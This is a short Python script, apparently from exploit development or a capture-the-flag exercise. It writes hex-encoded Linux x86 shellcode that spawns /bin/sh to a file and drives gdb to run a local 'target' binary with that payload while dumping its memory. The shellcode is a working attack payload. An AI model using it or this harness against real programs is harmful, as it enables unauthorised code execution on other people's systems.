import subprocess
import time

# Create the shellcode binary first
shellcode_hex = "6a68682f2f2f73682f62696e89e368010101018134247269010131c9516a045901e15189e131d26a4b5883f040cd80"
shellcode = bytes.fromhex(shellcode_hex)

# Write to file
with open('sc.bin', 'wb') as f:
    f.write(shellcode)

# Create gdb commands
gdb_commands = f'''
set follow-fork-mode child
file ./target
set args $(cat sc.bin)
break main
run
x/100s 0xff8e1000+0x1000
x/100s 0xff8e1000+0x2000
x/100s 0xff8e1000+0x3000
quit
'''

with open('search.gdb', 'w') as f:
    f.write(gdb_commands)

# Run gdb
result = subprocess.run(['gdb', '-batch', '-x', 'search.gdb'], 
                       capture_output=True, text=True)
print(result.stdout)
if result.stderr:
    print("STDERR:", result.stderr)
